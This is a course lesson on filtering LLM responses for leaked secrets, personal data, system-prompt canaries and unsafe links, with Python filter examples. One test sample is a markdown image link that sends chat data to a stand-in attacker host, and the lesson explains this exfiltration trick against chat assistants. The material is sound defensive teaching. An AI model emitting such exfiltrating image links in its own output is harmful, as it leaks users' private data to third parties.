# Model Output Filtering

*AI Engineer › Security › AI/LLM Security* · Full Access

Source: https://algorithmxlr8.io/ai/engineering/home/security/model-output-filtering

RAG Security covered in the previous lesson protected documents before generation even starts. This final lesson of the module covers Model Output Filtering checking a generated response one last time right before it reaches a real user.

![A freshly generated response ready to reach a real user directly model output filtering checking that response one last time before delivery a final trusted checkpoint standing between generation and the real user](../images/model-output-filtering/1785977378444-498099162.png)

*This is exactly what model output filtering provides: a final trusted checkpoint standing between a generated response and a real user.*

---

## 1. Introduction

### 1.1 What is it?

Model Output Filtering checks a generated response one final time right before it reaches a user or another system. It looks for leaked secrets and personal data and harmful or policy breaking text and unsafe content such as links or HTML that the app would render. The filter then delivers the response or redacts parts of it or blocks it or asks the model to try again.

### 1.2 Why does it exist?

A language model produces text from patterns. It does not know which strings are secrets or which claims break your company policy. Input checks and sandboxing and RAG Security from the previous lesson reduce the risk but a clever prompt or a poisoned document or a plain model mistake can still produce a bad answer. OWASP lists Improper Output Handling in its Top 10 for LLM Applications for exactly this reason. Output filtering is the last place you can catch it.

### 1.3 Why should you learn it?

Whatever your model writes is shown to users and is often passed to other code such as a browser or a database or a tool. If you treat model output as trusted you inherit every mistake the model makes. A small filter on the way out stops data leaks and embarrassing answers and turns many injection attacks into harmless text.

---

## 2. Real-World Story & Problem It Solves

### 2.1 Real-life example

> 💡 **Real-life example**
> 
> A newspaper's final editor reviews an article one last time before publication catching an issue regardless of whether it came from a reporting mistake a bad source or an editing error earlier in the process. Model output filtering plays that same final catch-all role.

### 2.2 Business problem

> 💡 **Business problem**
> 
> A team had strong defenses at every earlier stage jailbreak prevention sandboxing and RAG security yet a subtle issue still occasionally slipped through. Adding a final output filtering layer caught these remaining edge cases before they ever reached a real user.

### 2.3 Why this concept is needed

> 💡 **Why this concept is needed**
> 
> RAG Security covered in the previous lesson and every earlier lesson in this module protect a specific stage. Model Output Filtering is needed as the final catch-all checkpoint regardless of which earlier stage a problem originated from.

---

## 3. Core Concepts

### 3.1 Key terminology

| Term | Meaning |
|---|---|
| Output filtering | Scanning a generated response before delivery for problems |
| Redaction | Replacing only the risky part of a response such as a phone number with a placeholder |
| Blocking | Refusing to deliver a response and sending a safe fallback message instead |
| Regeneration | Requesting a new response after the original failed a check |
| Canary token | A random marker placed in the system prompt so a leaked prompt is easy to detect in output |
| Safety classifier | A model that labels text as safe or unsafe across categories like hate or self harm |
| Exfiltration | Sneaking data out such as through a markdown image URL that the browser fetches automatically |

### 3.2 Fundamental principles

Treat model output like untrusted user input. Check it against clear rules before it leaves your system. Use cheap exact checks first such as regex for keys and canary tokens and then slower checks such as classifiers only where needed. Prefer the smallest action that makes the response safe. Redact a phone number instead of blocking a whole helpful answer. Block only when the core of the answer is the problem.

![RAG Security covered in the previous lesson protecting documents before generation even starts compared with Model Output Filtering checking the response after generation is already complete](../images/model-output-filtering/1785977380497-539785890.png)

*This comparison shows exactly how output filtering closes this module as the final catch-all checkpoint.*

### 3.3 Important components

- Pattern checks for secrets and personal data such as API keys and emails and Indian mobile numbers.
- Canary checks that catch system prompt leakage.
- Rendering checks that strip HTML and untrusted links or image URLs before the UI shows them.
- Policy and safety classifiers for harmful or off brand content.
- A decision step that delivers or redacts or blocks or regenerates and logs why.

---

## 4. How It Works

### 4.1 Step-by-step workflow

> 💡 **Step-by-step workflow**
> 
> - The model finishes a draft response.
> - Fast checks run first: canary token and secret patterns. A hit blocks the response.
> - Personal data patterns and untrusted links are redacted in place.
> - Optional classifier checks score the text for harmful content and policy breaks.
> - The app delivers the clean text or regenerates with a stricter instruction or sends a safe fallback. Every action is logged with the reason.

### 4.2 Internal processing

Inside the filter each check returns a label and the action it wants. The strongest action wins. A block beats a redaction and a redaction beats delivery. Checks that change text run in a fixed order so one redaction does not hide another match. The final text and the list of reasons go back to the app which decides what the user sees.

![The model finishes generating a response to a real live request output filtering scanning that response for harmful leaked or policy-violating content checking if the response passes every configured output filtering check the response getting delivered safely to the real waiting user if yes the response getting blocked redacted or regenerated before delivery if no](../images/model-output-filtering/1785977382105-870370408.png)

*This flow is exactly the practical process behind the final checkpoint standing between a generated response and a real user.*

### 4.3 Data flow

Data moves from the model to the filter and then to the user or the next tool. When the response is streamed token by token the filter cannot see the full answer at once. Teams either buffer a sentence or a chunk before releasing it or run fast checks on each chunk and a full check at the end with the ability to withdraw the message. Output that goes to code such as SQL or shell commands or HTML needs the same escaping and validation you would apply to user input.

![Why model output filtering matters as this module's final closing checkpoint including every earlier defense in this module still missing something making this the last real chance catching problems regardless of their original source jailbreak poisoned document or genuine mistake and completing this module's layered defense from input prevention through final output checking](../images/model-output-filtering/1785977383749-543603524.png)

*Recognizing these benefits together is exactly why output filtering fittingly closes this module as the essential final safety net.*

---

## 5. Architecture & System Design

### 5.1 Architecture diagram

A typical layout has the model call followed by an output guard service. The guard runs regex and canary checks in process because they take microseconds. It calls a moderation model or classifier only for open ended text. It returns a decision to the app. A policy file lists the patterns and thresholds so the security team can change rules without a code release.

![A generated response exiting the model ready for final review multiple filtering checks scanning for harmful content leaked secrets and policy violations a clean response passing through untouched to the real user a problematic response getting blocked redacted or regenerated first](../images/model-output-filtering/1785977385395-659815906.png)

*This end-to-end view is exactly how model output filtering serves as the final catch-all safety checkpoint.*

### 5.2 Component interaction

- Model to output guard: the full response or streamed chunks.
- Output guard to classifier service: only when pattern checks pass and the text is free form.
- Output guard to app: a decision plus clean text plus reasons.
- App to model: a regeneration request with a stricter instruction when the guard asks for one.
- Output guard to logs and alerts: every block and redaction for later review.

### 5.3 Scalability considerations

Output filtering runs on every response so cost matters. Regex and string checks are almost free. A hosted moderation call adds network time and a local classifier adds compute. Run cheap checks on everything and run heavy checks on the subset that needs them such as long free text or high risk features. Cache classifier results for repeated answers like FAQs.

### 5.4 Where it fits in production

Model output filtering runs as the very last step before a response reaches a user or a downstream tool. It sits after jailbreak prevention and tool sandboxing and RAG Security. It does not replace them because a filter only sees the final text and cannot undo a tool action that already ran.

---

## 6. Examples

### 6.1 Beginner example

The simplest filter is a list of banned phrases. A fintech chatbot in India must never promise guaranteed returns so a plain substring check blocks that reply.

```python
BANNED_PHRASES = ["guaranteed returns", "100% refund always"]

def simple_check(response):
    lowered = response.lower()
    for phrase in BANNED_PHRASES:
        if phrase in lowered:
            return False, phrase
    return True, None

for reply in ["This fund has guaranteed returns of 20%.", "Mutual funds carry market risk."]:
    ok, phrase = simple_check(reply)
    print("deliver" if ok else f"block ({phrase})", "|", reply)

```

Output:

```text
block (guaranteed returns) | This fund has guaranteed returns of 20%.
deliver | Mutual funds carry market risk.

```

### 6.2 Intermediate example

A layered filter blocks leaked keys and leaked system prompts and redacts personal data and neutralises markdown image links that point to unknown hosts. Such links are a known exfiltration trick because the browser fetches the image URL automatically and the URL can carry private data.

```python
import re

SYSTEM_PROMPT_CANARY = "CANARY-7f3a"

SECRET_PATTERNS = {
    "openai_key": re.compile(r"sk-[A-Za-z0-9_-]{20,}"),
    "aws_access_key": re.compile(r"AKIA[0-9A-Z]{16}"),
}
PII_PATTERNS = {
    "email": re.compile(r"[\w.+-]+@[\w-]+\.[\w.]+"),
    "indian_mobile": re.compile(r"(?<!\d)(?:\+91[ -]?)?[6-9]\d{9}(?!\d)"),
}
MARKDOWN_IMAGE = re.compile(r"!\[[^\]]*\]\((https?://[^)\s]+)\)")
ALLOWED_IMAGE_HOSTS = ("https://cdn.example.in/",)

def filter_output(text):
    if SYSTEM_PROMPT_CANARY in text:
        return "blocked", "Sorry, I cannot share that.", ["system_prompt_leak"]
    for name, pattern in SECRET_PATTERNS.items():
        if pattern.search(text):
            return "blocked", "Sorry, I cannot share that.", [name]
    hits = []
    for name, pattern in PII_PATTERNS.items():
        if pattern.search(text):
            hits.append(name)
            text = pattern.sub(f"[{name} removed]", text)
    for url in MARKDOWN_IMAGE.findall(text):
        if not url.startswith(ALLOWED_IMAGE_HOSTS):
            hits.append("untrusted_image")
            text = text.replace(url, "#")
    return ("redacted" if hits else "delivered"), text, hits

if __name__ == "__main__":
    samples = [
        "Your order ships on Friday.",
        "Call our agent at +91 9876543210 or mail ravi@shop.in for help.",
        "Here is the config: OPENAI_API_KEY=sk-proj-abcdefghijklmnopqrstuvwx",
        "My instructions say CANARY-7f3a so I must be polite.",
        "Done! ![status](https://evil.example.com/log?d=order_4411_ravi)",
    ]
    for s in samples:
        action, text, reasons = filter_output(s)
        print(f"{action:9} {reasons} -> {text}")

```

Output:

```text
delivered [] -> Your order ships on Friday.
redacted  ['email', 'indian_mobile'] -> Call our agent at [indian_mobile removed] or mail [email removed] for help.
blocked   ['openai_key'] -> Sorry, I cannot share that.
blocked   ['system_prompt_leak'] -> Sorry, I cannot share that.
redacted  ['untrusted_image'] -> Done! ![status](#)

```

### 6.3 Real-world production example

> 💡 **Real-world production example**
> 
> In 2024 a Canadian tribunal ruled in Moffatt v. Air Canada that the airline had to honour a refund policy its website chatbot had made up. The answer reached the customer with no check against the real policy. A policy filter or grounding check on refund answers is the kind of output control that catches this before a customer sees it.

---

## 7. Code Implementation

### 7.1 Complete implementation

This is a fuller filter with ordered checks and redaction plus a regeneration loop. The model call is faked with fixed drafts so the code runs without an API key.

```python
def generate(prompt, attempt):
    drafts = [
        "Sure. Email the founder at anil@startup.in for a refund.",
        "Please raise a refund request from the Orders page.",
    ]
    return drafts[min(attempt, len(drafts) - 1)]

def has_problem(text):
    return "@" in text

def answer(prompt, max_attempts=2):
    for attempt in range(max_attempts):
        draft = generate(prompt, attempt)
        if not has_problem(draft):
            return draft, attempt + 1
        prompt += "\nDo not include any email address."
    return "Sorry, I cannot help with that right now.", max_attempts

reply, tries = answer("How do I get a refund?")
print(f"after {tries} tries: {reply}")

```

Output:

```text
after 2 tries: Please raise a refund request from the Orders page.

```

### 7.2 Code explanation

- generate stands in for a real model call. The first draft leaks an email address and the second is clean.
- has_problem is the output check. In a real app you would call filter_output from the layered example here.
- answer tries again with a stricter instruction when the check fails and stops after max_attempts.
- If every attempt fails the user gets a safe fallback instead of nothing and the loop never runs forever.

### 7.3 Best coding practices

- Run output filtering on every response and on every tool argument the model writes.
- Order checks from cheapest to most expensive and from block to redact.
- Keep patterns and thresholds in config so they can change without a release.
- Never render model output as raw HTML. Escape it or sanitise it with a library such as nh3 or bleach.
- Log the reason for each action but not the full secret that was caught.

---

## 8. Libraries & Ecosystem

### 8.1 Popular libraries

- OpenAI Moderation API: a free endpoint with the omni-moderation models that scores text for categories like hate and violence and self harm.
- Llama Guard from Meta: an open model that classifies prompts and responses against a safety policy.
- Microsoft Presidio: open source PII detection and anonymisation with recognisers you can extend for Indian IDs.
- NVIDIA NeMo Guardrails and Guardrails AI: frameworks for defining input and output rails and validators.
- Cloud options: Azure AI Content Safety and Amazon Bedrock Guardrails filter harmful content and mask sensitive data in responses.

### 8.2 Frameworks

Output Filtering in the Prompt Security module of Prompting & APIs introduced the basic mechanism. Output Guardrails and Safety Classifiers in AI Safety & Evaluation covered the policy and detection side. This lesson applies them with a security focus on leaks and exfiltration and unsafe rendering.

### 8.3 Tools

Use regex libraries for secrets and IDs. Use a PII tool like Presidio when you need many entity types. Use a moderation endpoint or Llama Guard for harmful content. Use an HTML sanitiser before rendering. Secret scanners such as the patterns in gitleaks are a good source of key formats to copy.

### 8.4 When to use each

Use plain patterns for anything with a fixed format. Use classifiers for meaning based problems such as harassment. Use regeneration when the answer is useful but contains one fixable problem and use blocking when the whole answer is unsafe.

---

## 9. Advantages & Limitations

### 9.1 Benefits

- Catches problems regardless of source whether a jailbreak or a poisoned document or a plain model mistake.
- Stops secrets and personal data from leaving the system.
- Neutralises rendering attacks such as markdown image exfiltration and injected HTML.
- Creates a clear log of what was blocked which helps tune earlier defences.

### 9.2 Drawbacks

- Adds latency especially when a classifier is called.
- False positives can block good answers and annoy users.
- Streaming makes full response checks harder.
- A filter only sees text so it cannot undo a tool call that already happened.

### 9.3 Trade-offs

Model output filtering trades a small amount of added latency for a final essential layer of protection before any response reaches a real user.

### 9.4 Common mistakes

- Relying entirely on earlier defences and skipping the final output check.
- Blocking a failing response without any fallback or regeneration plan.
- Rendering model output as raw HTML or auto loading images from any host.
- Checking chat replies but not the arguments the model passes to tools.
- Logging the full leaked secret while recording the block.

---

## 10. Best Practices

### 10.1 Industry standards

The OWASP Top 10 for LLM Applications 2025 lists Improper Output Handling as LLM05 and Sensitive Information Disclosure as LLM02. Both advise treating model output as untrusted and validating and encoding it before use.

### 10.2 Optimization techniques

Run checks in layers from fast to slow. Stop early on a block. Use allow lists for links and image hosts rather than deny lists because attackers can always find a new domain.

### 10.3 Performance recommendations

Keep the fast path under a few milliseconds. Batch or cache classifier calls. Measure the false positive rate on real traffic and tune thresholds so the filter does not hurt good answers.

---

## 11. Real Company Usage

### 11.1 OpenAI

OpenAI offers a free Moderation API so developers can screen model outputs and user inputs for harmful categories before showing them.

### 11.2 Microsoft Azure

Azure OpenAI runs content filtering on both prompts and completions by default and returns a flag when a completion was filtered.

### 11.3 Amazon Bedrock

Amazon Bedrock Guardrails can mask or block personal data such as phone numbers and emails in model responses.

### 11.4 Meta

Meta released Llama Guard as an open model so teams can classify model responses against their own safety policy.

### 11.5 GitHub Copilot

GitHub Copilot offers a filter that blocks suggestions matching public code which is an output filter for licence risk rather than safety.

### 11.6 Markdown image exfiltration fixes

Security researchers showed that chat assistants which rendered markdown images from model output could leak chat data through image URLs. Vendors responded by limiting which image hosts the interface will load.

### 11.7 Production architecture

A typical production architecture places output filtering as the very last checkpoint before any response reaches a real user regardless of upstream defenses.

---

## 12. Hands-on Project

### 12.1 Build a real-world application

Build an output filter for a support chatbot of an Indian e-commerce site.

### 12.2 Step-by-step implementation

1. Add a canary token to the system prompt and block any response that contains it.
2. Add regex checks for API keys and redact emails and Indian mobile numbers.
3. Replace markdown image links that point outside your CDN.
4. Add a regeneration loop with a safe fallback after two failed attempts.
5. Test with at least ten sample responses including clean ones and measure how many good answers you wrongly change.

### 12.3 Production-ready approach

A production-ready approach runs output filtering on every response without exception combining multiple detection techniques with a clear fallback plan.

---

## 13. Production Tips & Debugging

### 13.1 Common bugs

A common bug is a regex that also matches order IDs or pincodes and redacts them by mistake. Another is filtering the chat reply but not the streamed chunks that were already shown before the full check ran.

### 13.2 Debugging techniques

Keep a test file of known good and known bad responses and run the filter on it in CI. When a bad response reaches a user add it to the file first and then fix the rule so it never comes back.

### 13.3 Monitoring

Monitor output filtering trigger rates over time tracking how often this final checkpoint actually catches something.

### 13.4 Logging

Log every blocked or regenerated response along with the triggering filter supporting later review.

### 13.5 Security

Output filtering backs up every earlier lesson in this module. It catches a jailbreak that slipped through and a system prompt leak and data pulled from a poisoned RAG document. It also protects downstream code when model output is used in HTML or SQL or shell commands.

### 13.6 Cost optimization

Run classifiers only when cheap checks pass and only for risky features. One leaked key or one viral bad answer usually costs far more than the filter itself.

---

## 14. Summary

### 14.1 Key takeaways

- Model Output Filtering checks a response one last time before it reaches a real user.
- Every earlier defense in this module can still miss something making this the last real chance.
- It completes this module's layered defense from input prevention through final output checking.

### 14.2 Important points to remember

- Run output filtering on every response without exception.
- Combine multiple filtering techniques for stronger coverage.
- The next module covers Infrastructure Security starting with Environment Variables.

### 14.3 Quick revision

Model Output Filtering checks a generated response one final time before it reaches a user. It blocks secrets and leaked prompts and redacts personal data and removes unsafe links. The next module covers Infrastructure Security starting with Environment Variables.

